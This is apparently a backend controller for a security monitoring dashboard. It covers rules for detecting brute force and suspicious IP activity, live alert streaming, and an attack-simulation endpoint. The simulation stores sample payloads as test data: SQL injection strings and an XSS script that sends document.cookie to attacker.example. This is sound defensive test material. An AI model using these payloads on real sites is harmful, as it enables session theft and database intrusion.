import mongoose from "mongoose";
import SecurityEvent from "../models/SecurityEvent.js";
import { logAuditEvent } from "../utils/auditLogger.js";

const sseClients = new Set();
let socketAlertBroadcaster = null;

export const registerSocketAlertBroadcaster = (fn) => {
  socketAlertBroadcaster = typeof fn === "function" ? fn : null;
};

export const getClientIp = (req) => {
  const forwarded = req.headers?.["x-forwarded-for"];
  if (typeof forwarded === "string" && forwarded.trim()) {
    return forwarded.split(",")[0].trim();
  }
  const raw = req.ip || req.socket?.remoteAddress || "127.0.0.1";
  return raw.startsWith("::ffff:") ? raw.slice(7) : raw;
};

const toEventDto = (doc) => ({
  id: String(doc._id),
  eventType: doc.eventType,
  severity: doc.severity,
  sourceIp: doc.sourceIp,
  destinationIp: doc.destinationIp,
  targetResource: doc.targetResource,
  actorEmail: doc.actorEmail,
  protocol: doc.protocol,
  status: doc.status,
  summary: doc.summary,
  rawPayload: doc.rawPayload,
  source: doc.source,
  isTest: Boolean(doc.isTest),
  ruleTriggered: doc.ruleTriggered,
  acknowledgedBy: doc.acknowledgedBy,
  createdAt: doc.createdAt,
});

const broadcastAlert = (eventDoc) => {
  const dto = toEventDto(eventDoc);

  if (socketAlertBroadcaster) {
    try {
      socketAlertBroadcaster(dto);
    } catch {
      // Non-blocking broadcast
    }
  }

  if (sseClients.size === 0) return;
  const payload = JSON.stringify(dto);
  for (const res of sseClients) {
    try {
      res.write(`event: alert\ndata: ${payload}\n\n`);
    } catch {
      sseClients.delete(res);
    }
  }
};

export const evaluateDetectionRules = async (created, deps = {}) => {
  const countRecent =
    deps.countRecent ||
    ((query) => SecurityEvent.countDocuments(query));
  const createAlert =
    deps.createAlert ||
    ((doc) => SecurityEvent.create(doc));

  const isTest = Boolean(created.isTest) || created.source === "test_simulation";
  const source = isTest ? "test_simulation" : created.source || "live_auth";
  const generatedAlerts = [];
  const tenMinutesAgo = new Date(Date.now() - 10 * 60 * 1000);
  const fifteenMinutesAgo = new Date(Date.now() - 15 * 60 * 1000);

  // Rule 1: Brute-force / repeated authentication failures from same IP or targeting same account
  if (created.eventType === "AUTH_FAILURE") {
    const ipFailures = await countRecent({
      eventType: "AUTH_FAILURE",
      sourceIp: created.sourceIp,
      isTest,
      createdAt: { $gte: tenMinutesAgo },
    });

    const emailFailures = created.actorEmail
      ? await countRecent({
          eventType: "AUTH_FAILURE",
          actorEmail: created.actorEmail,
          isTest,
          createdAt: { $gte: tenMinutesAgo },
        })
      : 0;

    const maxFailures = Math.max(ipFailures, emailFailures);

    if (maxFailures >= 3) {
      const bfSeverity = maxFailures >= 5 ? "Critical" : "High";
      const alert = await createAlert({
        eventType: "BRUTE_FORCE",
        severity: bfSeverity,
        sourceIp: created.sourceIp,
        destinationIp: created.destinationIp || "10.0.0.10",
        targetResource: created.targetResource || "/api/users/login",
        actorEmail: created.actorEmail || "",
        protocol: created.protocol || "AUTH",
        status: "Open",
        summary: `${isTest ? "[TEST] " : ""}Brute-force pattern detected: ${maxFailures} failed logins in 10m from ${created.sourceIp}${
          created.actorEmail ? ` targeting ${created.actorEmail}` : ""
        }.`,
        rawPayload: `failures_10m=${maxFailures}`,
        source,
        isTest,
        ruleTriggered: "RULE-AUTH-BF-01",
      });
      generatedAlerts.push(alert);
    }
  }

  // Rule 2: Successful authentication after repeated failures from same IP
  if (created.eventType === "AUTH_SUCCESS") {
    const priorFailures = await countRecent({
      eventType: "AUTH_FAILURE",
      sourceIp: created.sourceIp,
      isTest,
      createdAt: { $gte: fifteenMinutesAgo },
    });

    if (priorFailures >= 2) {
      const alert = await createAlert({
        eventType: "SUSPICIOUS_LOGIN",
        severity: "High",
        sourceIp: created.sourceIp,
        destinationIp: created.destinationIp || "10.0.0.10",
        targetResource: created.targetResource || "/api/users/login",
        actorEmail: created.actorEmail || "",
        protocol: created.protocol || "AUTH",
        status: "Open",
        summary: `${isTest ? "[TEST] " : ""}Suspicious login: authentication succeeded for ${
          created.actorEmail || "account"
        } from ${created.sourceIp} after ${priorFailures} recent failures.`,
        rawPayload: `prior_failures_15m=${priorFailures}`,
        source,
        isTest,
        ruleTriggered: "RULE-AUTH-COMP-03",
      });
      generatedAlerts.push(alert);
    }
  }

  // Rule 3: High-volume suspicious IP activity across attack vectors
  if (
    ["PORT_SCAN", "SQL_INJECTION", "XSS_ATTEMPT", "RATE_LIMIT_EXCEEDED"].includes(
      created.eventType
    )
  ) {
    const burstCount = await countRecent({
      sourceIp: created.sourceIp,
      eventType: {
        $in: [
          "AUTH_FAILURE",
          "PORT_SCAN",
          "SQL_INJECTION",
          "XSS_ATTEMPT",
          "RATE_LIMIT_EXCEEDED",
        ],
      },
      isTest,
      createdAt: { $gte: fifteenMinutesAgo },
    });

    if (burstCount >= 4) {
      const alert = await createAlert({
        eventType: "SUSPICIOUS_IP",
        severity: burstCount >= 6 ? "Critical" : "High",
        sourceIp: created.sourceIp,
        destinationIp: created.destinationIp || "10.0.0.10",
        targetResource: created.targetResource || "/",
        actorEmail: created.actorEmail || "",
        protocol: created.protocol || "TCP",
        status: "Open",
        summary: `${isTest ? "[TEST] " : ""}Suspicious IP ${created.sourceIp}: ${burstCount} hostile/anomalous events in 15m.`,
        rawPayload: `hostile_events_15m=${burstCount}`,
        source,
        isTest,
        ruleTriggered: "RULE-IP-REP-02",
      });
      generatedAlerts.push(alert);
    }
  }

  return generatedAlerts;
};

/**
 * Persists a security event and runs real-time threat correlation rules.
 * Handles DB unavailability gracefully when called in degraded mode.
 */
export const recordSecurityEvent = async (input) => {
  const isTest = Boolean(input.isTest) || input.source === "test_simulation";
  const source = isTest ? "test_simulation" : input.source || "live_auth";

  if (mongoose.connection.readyState !== 1) {
    const transient = {
      _id: `transient-${Date.now()}-${Math.random().toString(36).slice(2, 6)}`,
      eventType: input.eventType,
      severity: input.severity || "Low",
      sourceIp: (input.sourceIp || "127.0.0.1").trim(),
      destinationIp: input.destinationIp || "10.0.0.10",
      targetResource: input.targetResource || "/api/users/login",
      actorEmail: (input.actorEmail || "").trim().toLowerCase(),
      protocol: input.protocol || "HTTP",
      status: input.status || "Open",
      summary: input.summary,
      rawPayload: input.rawPayload || "",
      source,
      isTest,
      ruleTriggered: input.ruleTriggered || "",
      createdAt: new Date().toISOString(),
    };
    if (["High", "Critical"].includes(transient.severity)) {
      broadcastAlert(transient);
    }
    return { event: transient, generatedAlerts: [], persisted: false };
  }

  const created = await SecurityEvent.create({
    eventType: input.eventType,
    severity: input.severity || "Low",
    sourceIp: (input.sourceIp || "127.0.0.1").trim(),
    destinationIp: input.destinationIp || "10.0.0.10",
    targetResource: input.targetResource || "/api/users/login",
    actorEmail: (input.actorEmail || "").trim().toLowerCase(),
    protocol: input.protocol || "HTTP",
    status: input.status || "Open",
    summary: input.summary,
    rawPayload: input.rawPayload || "",
    source,
    isTest,
    ruleTriggered: input.ruleTriggered || "",
  });

  if (["High", "Critical"].includes(created.severity)) {
    broadcastAlert(created);
  }

  const generatedAlerts = await evaluateDetectionRules(created);
  for (const alert of generatedAlerts) {
    broadcastAlert(alert);
    await logAuditEvent({
      action: `ALERT_${alert.eventType}`,
      category: "security",
      severity: alert.severity === "Critical" ? "critical" : "warning",
      actorEmail: alert.actorEmail,
      target: alert.targetResource,
      ipAddress: alert.sourceIp,
      details: alert.summary,
      isTest: alert.isTest,
    });
  }

  return { event: created, generatedAlerts, persisted: true };
};

export const streamAlerts = (req, res) => {
  res.setHeader("Content-Type", "text/event-stream");
  res.setHeader("Cache-Control", "no-cache");
  res.setHeader("Connection", "keep-alive");
  res.flushHeaders?.();

  res.write(`event: connected\ndata: ${JSON.stringify({ status: "connected" })}\n\n`);
  sseClients.add(res);

  const keepAlive = setInterval(() => {
    try {
      res.write(`: heartbeat\n\n`);
    } catch {
      clearInterval(keepAlive);
      sseClients.delete(res);
    }
  }, 25000);

  req.on("close", () => {
    clearInterval(keepAlive);
    sseClients.delete(res);
  });
};

export const getSecurityOverview = async (req, res, next) => {
  try {
    if (mongoose.connection.readyState !== 1) {
      return res.json({
        dbAvailable: false,
        totalEvents: 0,
        openAlerts: 0,
        authFailures24h: 0,
        flaggedIpCount: 0,
        severityBreakdown: { Critical: 0, High: 0, Medium: 0, Low: 0 },
        eventTypeBreakdown: [],
        topSuspiciousIps: [],
        timeline: [],
        recentAlerts: [],
      });
    }

    const last24h = new Date(Date.now() - 24 * 60 * 60 * 1000);

    const [
      totalEvents,
      openAlerts,
      severityAgg,
      typeAgg,
      topIpsAgg,
      timelineAgg,
      recentAlertsDocs,
      authFailures24h,
    ] = await Promise.all([
      SecurityEvent.countDocuments(),
      SecurityEvent.countDocuments({
        status: { $in: ["Open", "Investigating"] },
        severity: { $in: ["High", "Critical"] },
      }),
      SecurityEvent.aggregate([
        { $group: { _id: "$severity", count: { $sum: 1 } } },
      ]),
      SecurityEvent.aggregate([
        { $group: { _id: "$eventType", count: { $sum: 1 } } },
        { $sort: { count: -1 } },
      ]),
      SecurityEvent.aggregate([
        {
          $group: {
            _id: "$sourceIp",
            totalEvents: { $sum: 1 },
            failures: {
              $sum: {
                $cond: [
                  {
                    $in: [
                      "$eventType",
                      [
                        "AUTH_FAILURE",
                        "BRUTE_FORCE",
                        "PORT_SCAN",
                        "SQL_INJECTION",
                        "XSS_ATTEMPT",
                        "SUSPICIOUS_IP",
                      ],
                    ],
                  },
                  1,
                  0,
                ],
              },
            },
            criticalOrHigh: {
              $sum: {
                $cond: [{ $in: ["$severity", ["High", "Critical"]] }, 1, 0],
              },
            },
            lastSeen: { $max: "$createdAt" },
            hasTestOnly: { $min: "$isTest" },
          },
        },
        { $sort: { criticalOrHigh: -1, failures: -1, totalEvents: -1 } },
        { $limit: 8 },
      ]),
      SecurityEvent.aggregate([
        { $match: { createdAt: { $gte: last24h } } },
        {
          $group: {
            _id: {
              $dateToString: { format: "%Y-%m-%d %H:00", date: "$createdAt" },
            },
            total: { $sum: 1 },
            highCritical: {
              $sum: {
                $cond: [{ $in: ["$severity", ["High", "Critical"]] }, 1, 0],
              },
            },
          },
        },
        { $sort: { _id: 1 } },
        { $limit: 12 },
      ]),
      SecurityEvent.find({ severity: { $in: ["High", "Critical"] } })
        .sort({ createdAt: -1 })
        .limit(12),
      SecurityEvent.countDocuments({
        eventType: "AUTH_FAILURE",
        createdAt: { $gte: last24h },
      }),
    ]);

    const severityBreakdown = { Critical: 0, High: 0, Medium: 0, Low: 0 };
    for (const item of severityAgg) {
      if (item._id in severityBreakdown) {
        severityBreakdown[item._id] = item.count;
      }
    }

    res.json({
      totalEvents,
      openAlerts,
      authFailures24h,
      flaggedIpCount: topIpsAgg.filter((i) => i.criticalOrHigh > 0 || i.failures > 0).length,
      severityBreakdown,
      eventTypeBreakdown: typeAgg.map((t) => ({
        eventType: t._id,
        count: t.count,
      })),
      topSuspiciousIps: topIpsAgg.map((ip) => ({
        ip: ip._id,
        totalEvents: ip.totalEvents,
        failures: ip.failures,
        highCritical: ip.criticalOrHigh,
        lastSeen: ip.lastSeen,
        isTestOnly: Boolean(ip.hasTestOnly),
      })),
      timeline: timelineAgg.map((bucket) => ({
        bucket: bucket._id,
        total: bucket.total,
        highCritical: bucket.highCritical,
      })),
      recentAlerts: recentAlertsDocs.map(toEventDto),
    });
  } catch (error) {
    next(error);
  }
};

export const getSecurityEvents = async (req, res, next) => {
  try {
    if (mongoose.connection.readyState !== 1) {
      return res.json({
        dbAvailable: false,
        events: [],
        total: 0,
        page: 1,
        limit: 50,
      });
    }

    const {
      search = "",
      severity = "",
      eventType = "",
      status = "",
      source = "",
      ip = "",
      limit = "50",
      page = "1",
    } = req.query;

    const filter = {};
    if (severity && ["Low", "Medium", "High", "Critical"].includes(severity)) {
      filter.severity = severity;
    }
    if (eventType) {
      filter.eventType = eventType;
    }
    if (status && ["Open", "Investigating", "Mitigated", "Dismissed"].includes(status)) {
      filter.status = status;
    }
    if (source && ["live_auth", "api_ingest", "test_simulation"].includes(source)) {
      filter.source = source;
    }
    if (ip && typeof ip === "string") {
      filter.sourceIp = ip.trim();
    }
    if (search && typeof search === "string" && search.trim()) {
      const escaped = search.trim().replace(/[.*+?^${}()|[\]\\]/g, "\\$&");
      const regex = new RegExp(escaped, "i");
      filter.$or = [
        { sourceIp: regex },
        { actorEmail: regex },
        { summary: regex },
        { targetResource: regex },
        { ruleTriggered: regex },
      ];
    }

    const parsedLimit = Math.min(Math.max(parseInt(limit, 10) || 50, 1), 100);
    const parsedPage = Math.max(parseInt(page, 10) || 1, 1);

    const [items, total] = await Promise.all([
      SecurityEvent.find(filter)
        .sort({ createdAt: -1 })
        .skip((parsedPage - 1) * parsedLimit)
        .limit(parsedLimit),
      SecurityEvent.countDocuments(filter),
    ]);

    res.json({
      events: items.map(toEventDto),
      total,
      page: parsedPage,
      limit: parsedLimit,
    });
  } catch (error) {
    next(error);
  }
};

export const ingestSecurityEvent = async (req, res, next) => {
  try {
    const {
      eventType,
      severity = "Medium",
      sourceIp,
      destinationIp,
      targetResource,
      actorEmail,
      protocol = "HTTP",
      summary,
      rawPayload,
      isTest = false,
    } = req.body;

    if (!eventType || typeof summary !== "string" || !summary.trim()) {
      return res.status(400).json({
        message: "Event type and summary are required.",
      });
    }

    const result = await recordSecurityEvent({
      eventType,
      severity,
      sourceIp: sourceIp || getClientIp(req),
      destinationIp,
      targetResource,
      actorEmail,
      protocol,
      summary: summary.trim(),
      rawPayload,
      source: isTest ? "test_simulation" : "api_ingest",
      isTest: Boolean(isTest),
    });

    res.status(201).json({
      message: "Security event recorded.",
      event: toEventDto(result.event),
      generatedAlerts: result.generatedAlerts.map(toEventDto),
    });
  } catch (error) {
    next(error);
  }
};

export const simulateTestScenario = async (req, res, next) => {
  try {
    const { scenario = "brute_force", sourceIp: customIp } = req.body || {};
    const validScenarios = [
      "brute_force",
      "port_scan",
      "suspicious_ip",
      "sqli_probe",
      "xss_attempt",
      "multi_vector",
    ];
    const selected = validScenarios.includes(scenario) ? scenario : "brute_force";

    const defaultIps = {
      brute_force: "192.0.2.115",
      port_scan: "198.51.100.42",
      suspicious_ip: "198.51.100.99",
      sqli_probe: "203.0.113.77",
      xss_attempt: "203.0.113.88",
      multi_vector: "192.0.2.250",
    };

    const testIp =
      typeof customIp === "string" && customIp.trim()
        ? customIp.trim().slice(0, 64)
        : defaultIps[selected];

    const createdEvents = [];
    const triggeredAlerts = [];

    const pushResult = (resObj) => {
      createdEvents.push(resObj.event);
      triggeredAlerts.push(...resObj.generatedAlerts);
    };

    if (selected === "port_scan" || selected === "multi_vector") {
      for (const port of ["22", "80", "443", "3306"]) {
        pushResult(
          await recordSecurityEvent({
            eventType: "PORT_SCAN",
            severity: "Medium",
            sourceIp: testIp,
            destinationIp: "10.0.0.10",
            targetResource: `TCP:${port}`,
            protocol: "TCP",
            summary: `[TEST] Simulated SYN scan probe on port ${port} from ${testIp}`,
            rawPayload: `src=${testIp} dst=10.0.0.10 dpt=${port} flags=SYN`,
            source: "test_simulation",
            isTest: true,
          })
        );
      }
    }

    if (selected === "sqli_probe" || selected === "multi_vector") {
      pushResult(
        await recordSecurityEvent({
          eventType: "SQL_INJECTION",
          severity: "Critical",
          sourceIp: testIp,
          destinationIp: "10.0.0.10",
          targetResource: "/api/tasks?studentEmail=' OR '1'='1",
          protocol: "HTTPS",
          summary: `[TEST] Simulated SQL/NoSQL injection signature detected from ${testIp}`,
          rawPayload: `GET /api/tasks?q=' OR 1=1-- HTTP/1.1`,
          source: "test_simulation",
          isTest: true,
          ruleTriggered: "RULE-WAF-SQLI-04",
        })
      );
    }

    if (selected === "xss_attempt" || selected === "multi_vector") {
      pushResult(
        await recordSecurityEvent({
          eventType: "XSS_ATTEMPT",
          severity: "High",
          sourceIp: testIp,
          destinationIp: "10.0.0.10",
          targetResource: "/api/admin/announcements",
          protocol: "HTTPS",
          summary: `[TEST] Simulated reflected XSS payload detected from ${testIp}`,
          rawPayload: `<script>fetch('https://attacker.example/?c='+document.cookie)</script>`,
          source: "test_simulation",
          isTest: true,
          ruleTriggered: "RULE-WAF-XSS-06",
        })
      );
    }

    if (selected === "suspicious_ip") {
      const probes = [
        { eventType: "RATE_LIMIT_EXCEEDED", targetResource: "/api/users/login", summary: `[TEST] Simulated auth rate limit breach from ${testIp}` },
        { eventType: "PORT_SCAN", targetResource: "TCP:445", summary: `[TEST] Simulated SMB port 445 probe from ${testIp}` },
        { eventType: "SQL_INJECTION", targetResource: "/api/tasks", summary: `[TEST] Simulated SQLi parameter fuzzing from ${testIp}` },
        { eventType: "XSS_ATTEMPT", targetResource: "/api/ai/chat", summary: `[TEST] Simulated script injection probe from ${testIp}` },
      ];
      for (const p of probes) {
        pushResult(
          await recordSecurityEvent({
            eventType: p.eventType,
            severity: "Medium",
            sourceIp: testIp,
            destinationIp: "10.0.0.10",
            targetResource: p.targetResource,
            protocol: "HTTPS",
            summary: p.summary,
            rawPayload: `sim_vector=${p.eventType}`,
            source: "test_simulation",
            isTest: true,
          })
        );
      }
    }

    if (selected === "brute_force" || selected === "multi_vector") {
      for (let i = 1; i <= 4; i++) {
        pushResult(
          await recordSecurityEvent({
            eventType: "AUTH_FAILURE",
            severity: "Medium",
            sourceIp: testIp,
            destinationIp: "10.0.0.10",
            targetResource: "/api/users/login",
            actorEmail: "target-operator@sentinel.local",
            protocol: "AUTH",
            summary: `[TEST] Simulated failed login attempt #${i} from ${testIp}`,
            rawPayload: `attempt=${i} user=target-operator@sentinel.local`,
            source: "test_simulation",
            isTest: true,
          })
        );
      }
    }

    await logAuditEvent({
      action: "ATTACK_SIMULATION_EXECUTED",
      category: "security",
      severity: "warning",
      actorId: req.user?.id,
      actorEmail: req.user?.email,
      actorName: req.user?.name,
      actorRole: req.user?.role,
      target: testIp,
      ipAddress: getClientIp(req),
      details: `Ran simulated "${selected}" test scenario (${createdEvents.length} test events, ${triggeredAlerts.length} alerts).`,
      isTest: true,
    });

    res.status(201).json({
      message: `Simulated "${selected}" test events generated and evaluated by threat rules.`,
      scenario: selected,
      isTest: true,
      eventsCount: createdEvents.length,
      alertsGenerated: triggeredAlerts.length,
      events: createdEvents.map(toEventDto),
      alerts: triggeredAlerts.map(toEventDto),
    });
  } catch (error) {
    next(error);
  }
};

export const updateEventStatus = async (req, res, next) => {
  try {
    if (mongoose.connection.readyState !== 1) {
      return res.status(503).json({ message: "Database temporarily unavailable." });
    }

    if (!mongoose.isValidObjectId(req.params.id)) {
      return res.status(404).json({ message: "Security event not found." });
    }

    const { status } = req.body;
    if (!["Open", "Investigating", "Mitigated", "Dismissed"].includes(status)) {
      return res.status(400).json({ message: "Invalid event status." });
    }

    const updated = await SecurityEvent.findByIdAndUpdate(
      req.params.id,
      {
        status,
        acknowledgedBy: req.user?.name || req.user?.email || "Analyst",
      },
      { new: true }
    );

    if (!updated) {
      return res.status(404).json({ message: "Security event not found." });
    }

    await logAuditEvent({
      action: "ALERT_STATUS_UPDATED",
      category: "security",
      severity: "info",
      actorId: req.user?.id,
      actorEmail: req.user?.email,
      actorName: req.user?.name,
      actorRole: req.user?.role,
      target: String(updated._id),
      ipAddress: getClientIp(req),
      details: `Marked ${updated.eventType} (${updated.sourceIp}) as ${status}.`,
      isTest: updated.isTest,
    });

    res.json({
      message: `Event marked as ${status}.`,
      event: toEventDto(updated),
    });
  } catch (error) {
    next(error);
  }
};
